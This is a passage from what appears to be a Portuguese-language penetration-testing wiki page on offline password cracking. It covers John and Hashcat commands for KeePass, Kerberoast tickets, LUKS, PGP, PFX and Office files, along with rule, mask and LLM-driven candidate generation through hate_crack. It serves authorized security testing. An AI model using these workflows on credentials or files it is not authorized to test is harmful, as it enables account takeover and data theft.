keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>Imagem LUKS

#### <span class="translation-source-anchor" id="method-1"></span>Método 1

Instalação: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Método 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Outro tutorial de força bruta para LUKS: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>Chave privada PGP/GPG

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>Chave mestra DPAPI

Use [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) e depois john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Coluna protegida por senha do Open Office

Se você tiver um arquivo xlsx com uma coluna protegida por senha, poderá desprotegê-la:

- **Envie-o para o Google Drive** e a senha será removida automaticamente
- Para **removê-la** **manualmente**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>Certificados PFX

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Ferramentas

**Exemplos de hash:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Identificador de hash

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Listas de palavras

- **Rockyou**
- [**Prováveis listas de palavras**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Senhas**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Ferramentas de geração de listas de palavras**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Gerador avançado de sequências de teclas com caracteres base, mapa de teclado e percursos configuráveis.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>Mutação do John

Leia _**/etc/john/john.conf**_ e configure-o

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Ataques do Hashcat

- **Ataque de lista de palavras** (`-a 0`) com regras

**O Hashcat** já vem com uma **pasta que contém regras** , mas você pode encontrar [**outras regras interessantes aqui**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Explicação e perfil dos arquivos de regras

As regras do Hashcat executam opcodes da esquerda para a direita. Isso é fácil de interpretar mal quando as operações atuam na posição zero: `^e ^h ^t` acrescenta `e`, depois `h` e, em seguida, `t` no início, transformando assim `password` em `thepassword`. As substituições são comparações de bytes que diferenciam maiúsculas de minúsculas; por isso, uma regra como `sa@` não produz efeito sobre um `A` maiúsculo. Teste regras desconhecidas com palavras-base representativas em minúsculas, maiúsculas e com combinação de maiúsculas e minúsculas antes de gastar tempo de GPU com elas.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) pode mostrar cada candidato intermediário e resumir a distribuição de opcodes de um arquivo de regras completo. As contagens estáticas de opcodes revelam se um arquivo principalmente acrescenta, antepõe, substitui ou trunca caracteres. Elas não provam que uma regra quebrará uma senha, mas ajudam a selecionar um conjunto de regras compatível com os padrões de senha observados na população-alvo.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Reduza regras redundantes com logs de depuração

O modo de depuração do Hashcat registra as transformações das regras separadamente da saída normal de status e resultados. O modo `4` grava `baseword:rule:candidate`; o modo `5` acrescenta a lista de palavras de origem. Sempre defina `--debug-file` explicitamente. Caso contrário, o Hashcat abre `hashcat.debugfile` no diretório do perfil, e redirecionar stdout captura o fluxo do console, não esses registros. Os arquivos de depuração são abertos em modo de acréscimo; portanto, remova ou gire um arquivo antigo antes de uma nova medição e proteja-o, pois ele contém palavras-base e candidatos em texto simples.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Use `frequency` para encontrar as regras mais aplicadas, `basewords` para medir a cobertura de entradas distintas e `candidates` para contar as saídas distintas. A classificação de candidatos costuma ser o melhor ponto de partida para reduzir o conjunto, pois uma regra aplicada com frequência ainda pode fazer muitas entradas convergirem para candidatos duplicados. Copie as regras de maior valor para um arquivo menor, execute-o novamente contra os hashes restantes e compare os relatórios entre as execuções. O modo `5` também mostra se cada lista de palavras de origem contribui com palavras-base úteis; force a análise com `--debug-mode 4` ou `--debug-mode 5` quando os dois-pontos nos dados tornam ambígua a detecção automática.<sup>[[6]](#references)[[9]](#references)</sup>

- Ataque **combinador de listas de palavras**

É possível **combinar 2 listas de palavras em 1** com o Hashcat.\
Se a lista 1 contivesse a palavra **"hello"** e a segunda contivesse 2 linhas com as palavras **"world"** e **"earth"**. As palavras `helloworld` e `helloearth` serão geradas.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Ataques combinadores guiados por gramática (exemplo com Office criptografado)

Uma senha pode ser longa e conter várias classes de caracteres e, ainda assim, ter um **espaço de busca efetivo** pequeno quando segue uma gramática conhecida. Para um documento do Office criptografado obtido durante uma avaliação autorizada, `office2john.py` extrai o registro de verificação da senha; isso permite tentativas locais sem bloqueios, limitação de taxa ou MFA on-line. Isso não contorna a criptografia do documento.<sup>[[2]](#references)[[5]](#references)</sup>

Remova o campo do nome do arquivo que o John acrescenta ao início para que o Hashcat receba apenas o verificador:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Selecione `-m` a partir do prefixo extraído, e não da extensão do arquivo. O Hashcat associa `$office$*2007*`, `$office$*2010*` e `$office$*2013*` aos modos `9400`, `9500` e `9600`; os registros legados `$oldoffice$0/$1` e `$oldoffice$3/$4` usam os modos `9700` e `9800`, respectivamente.<sup>[[3]](#references)</sup>

Se informações obtidas de reutilização de senhas, políticas, dicas ou pessoas familiarizadas com o usuário revelarem uma estrutura como `<word><number><optional !><word>`, gere o prefixo que pode ser enumerado de forma independente como o dicionário à esquerda. Este exemplo testa números de `0` a `99`; substitua o intervalo e as transformações por evidências da avaliação.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

O modo de ataque `1` do Hashcat acrescenta cada linha do dicionário da direita a cada linha do dicionário da esquerda; assim, arquivos com `L` e `R` linhas geram `L × R` candidatos antes da aplicação de quaisquer regras. O comando a seguir destina-se especificamente a um registro legado `$oldoffice$3/$4`; altere o modo para outros formatos do Office.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Esse padrão de pré-processamento se aplica a outros formatos que podem ser verificados offline: enumere apenas opções plausíveis de maiúsculas e minúsculas, datas, separadores, dígitos ou pontuação para um componente e, em seguida, combine-o com o componente restante, em vez de tentar todas as combinações do comprimento nominal completo.<sup>[[4]](#references)[[5]](#references)</sup>

- **Ataque por máscara** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Valide os arquivos `.hcmask` antes de executar

Uma linha malformada pode passar despercebida entre máscaras válidas; por isso, valide o arquivo inteiro e o espaço de chaves estimado antes de iniciar o ataque. O HashcatRosetta informa a linha com erro e retorna um status diferente de zero se alguma máscara for inválida, tornando a verificação adequada para scripts ou CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Não normalize arquivos de máscara com analisadores genéricos de CSV ou texto. O Hashcat aceita conjuntos de caracteres personalizados de `?1` a `?8`, trata `#` como comentário apenas quando é o primeiro byte e remove escapes de barra invertida em uma única passagem antes de interpretar os tokens `?`. Portanto, espaços em branco antes de `#` fazem parte dos dados da máscara, e o escape pode alterar se uma sequência é literal ou um token de conjunto de caracteres.<sup>[[6]](#references)[[9]](#references)</sup>

- Ataque com lista de palavras + máscara (`-a 6`) / máscara + lista de palavras (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Execuções do Hashcat treinadas para o alvo com hate_crack

O [hate_crack](https://github.com/trustedsec/hate_crack) orquestra execuções locais do Hashcat depois que você tem um arquivo de hashes e sabe o modo do Hashcat correspondente. O próprio Hashcat precisa ser instalado separadamente. Clone com os submódulos, execute `make` e inicie uma sessão interativa; o modo `1000` do exemplo é NTLM, não um padrão universal. Clones existentes precisam executar `git submodule update --init --recursive` antes de usar as opções PCFG e PRINCE-LING.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Aprenda uma gramática com textos simples recuperados.** Execute uma passagem inicial com dicionário/regras e, em seguida, treine o `pcfg_cracker` com textos simples relevantes para o alvo. Defina `pcfgRuleset` em `config.json` como o conjunto de regras treinado e escolha PCFG (opção `20`) para transmitir estruturas prováveis ao Hashcat ou PRINCE-LING (`21`) para criar uma lista base do PRINCE orientada por gramática. Limite os dois geradores com `pcfgMaxCandidates` e `pcfgPrinceLingMaxCandidates`; o hate_crack não treina a gramática por você. O PCFG aprende a probabilidade de estruturas como palavra-base mais dígitos e símbolos, ao contrário da gramática fixa no [exemplo de combinador](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Mine regras a partir de senhas conhecidas.** Spoonman (menu `22`) recebe um corpus em texto simples, incluindo o arquivo `.out` não vazio da sessão atual, e deriva palavras-base em letras minúsculas, além de regras do Hashcat que reconstroem as senhas observadas. Ele classifica as regras pelo número de senhas do corpus que elas reproduzem. Comece pela faixa com cobertura de 50% das principais regras e só amplie se o espaço de chaves adicional se justificar; combine as palavras-base derivadas com outras listas de palavras relevantes quando a cobertura for limitada pela raiz ausente, e não pela mutação. O Hashcat aceita no máximo 31 funções por regra, e seu alfabeto de posições abrange apenas os índices `0`–`35`; o Spoonman usa uma palavra-base literal e uma regra sem operação quando não é possível codificar uma senha. Corpora muito grandes podem atingir o limite do contador de memória limitada; portanto, consulte a cobertura informada em vez de presumir uma reconstrução completa. Consulte [Comportamento das regras do Hashcat](#explain-and-profile-rule-files) antes de reutilizar a saída de forma independente.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Escolha um gerador com base nas evidências disponíveis.** O OMEN (`13`) treina um modelo de transições entre caracteres a partir de uma lista de senhas e enumera candidatos por ordem de probabilidade, até o limite definido por `omenMaxCandidates`. A força bruta de Markov (`15`) pode, em vez disso, criar uma tabela `.hcstat2` a partir das senhas descobertas no arquivo `.out` atual ou de uma lista selecionada e testar um intervalo incremental de comprimentos. Quando as informações sobre o alvo estão em prosa, e não em senhas, o N-gram (`16`) fornece um corpus, incluindo entradas gzip, ao `ngramX.bin`; o tamanho padrão do grupo é três. São alternativas, não três cópias da mesma lista de candidatos.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Expanda apenas conjuntos pequenos e plausíveis.** Permutation (`17`) reordena todos os caracteres de cada palavra de entrada; assim, até uma única palavra de oito caracteres gera `8!` ordenações. Combipow (`19`) emite combinações de subconjuntos não vazios de um conjunto curto de palavras de uma frase-senha; `-s` insere espaços, e a ferramenta rejeita mais de 63 linhas de entrada. Combinator (`6`) pode unir várias listas de palavras com separadores por meio de `--sepFill`; a concatenação comum de duas listas é coberta pelo [combinador nativo do Hashcat](#hashcat-attacks) acima.<sup>[[13]](#references)[[14]](#references)</sup>

**Controle o custo dos ataques adaptativos.** Fingerprint (`5`) expande iterativamente as senhas recém-descobertas usando fragmentos cada vez maiores, em vez de reexpandir todo o corpus a cada rodada; o limite do espaço de chaves das combinações ignora uma execução `-a 1` grande demais. Hybrid (`7`) testa decorações mais baratas `?s?d` antes das máscaras mais abrangentes `?a` de prefixo/sufixo, com a execução limitada por `hcatHybridMaxRuntime`. Isso importa porque o custo de uma execução híbrida é o tamanho da lista de palavras multiplicado pelo espaço da máscara; portanto, uma máscara ampla aplicada a uma lista grande pode superar em muito as execuções iniciais.<sup>[[13]](#references)[[14]](#references)</sup>

**Gere candidatos a partir de senhas recuperadas com um LLM local.** Depois que uma primeira execução produzir um `<hashfile>.out` não vazio, o ataque com LLM do hate_crack (menu principal `12`, submenu **Senhas descobertas** `3`) pode inferir palavras-base específicas do alvo, anos, sufixos e uso de maiúsculas e minúsculas e, em seguida, enviar novos candidatos ao Hashcat. Corpora pequenos podem incluir textos simples recuperados no prompt do modelo; corpora maiores são resumidos em estatísticas. Isso generaliza convenções observadas, em vez de apenas repetir as [regras](#explain-and-profile-rule-files) ou [máscaras](#hashcat-attacks) fixas acima.<sup>[[13]](#references)[[14]](#references)</sup>

Configure no `.env` do hate_crack um modelo Ollama local já servido; ele não baixa o modelo automaticamente. `OLLAMA_NO_CLOUD=true` rejeita modelos marcados como nuvem e endereços de endpoint externos. Um endpoint em localhost, por si só, não basta: o Ollama pode encaminhar remotamente um modelo `-cloud`, e os prompts podem conter textos simples recuperados ou estatísticas do corpus. Essa configuração ainda permite endpoints de redes privadas e não consegue descartar a possibilidade de um proxy de transporte; portanto, verifique o caminho de inferência antes de enviar dados do cliente.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Compare o rendimento de candidatos com as execuções mais baratas de regras, máscaras e modelos treinados para o alvo antes de alocar um orçamento maior. O modelo gera palpites; o Hashcat ainda os testa contra os hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Modos do Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Quebra de hashes do Linux — arquivo /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Quebra de hashes do Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Quebra de hashes de aplicativos comuns

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Por dentro do GoBruteforcer: padrões de servidor gerados por IA, senhas fracas e campanhas focadas em criptomoedas](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Código-fonte do conversor `office2john.py` do John the Ripper](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashes de exemplo e modos do Microsoft Office no Hashcat](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Ataque combinador do Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Planejamento patrimonial de credenciais](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repositório HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implementação do arquivo de depuração do Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Ajuda de linha de comando do Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: lendo a Pedra de Roseta da quebra de senhas](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repositório PCFG Cracker e instruções de uso](https://github.com/lakiw/pcfg_cracker)
- [11] [Repositório OMEN e guia do usuário](https://github.com/RUB-SysSec/OMEN)
- [12] [Problema original do Spoonman e projeto de derivação de regras](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repositório hate_crack e documentação de ataques](https://github.com/trustedsec/hate_crack)
- [14] [Novidades no hate_crack desde a versão 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Política de destinos de LLM do hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Instruções de uso do bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Tutorial de texto conhecido do bkcrack](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Repositório e uso do BruteSpray](https://github.com/x90skysn3k/brutespray)
- [19] [Repositório e uso do bruter](https://github.com/vflame6/bruter)
- [20] [Guia do usuário do Cobalt Strike: iniciando o Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Configurações do Neo4j: `dbms.security.auth_max_failed_attempts` e `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Bloqueio de usuários do Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
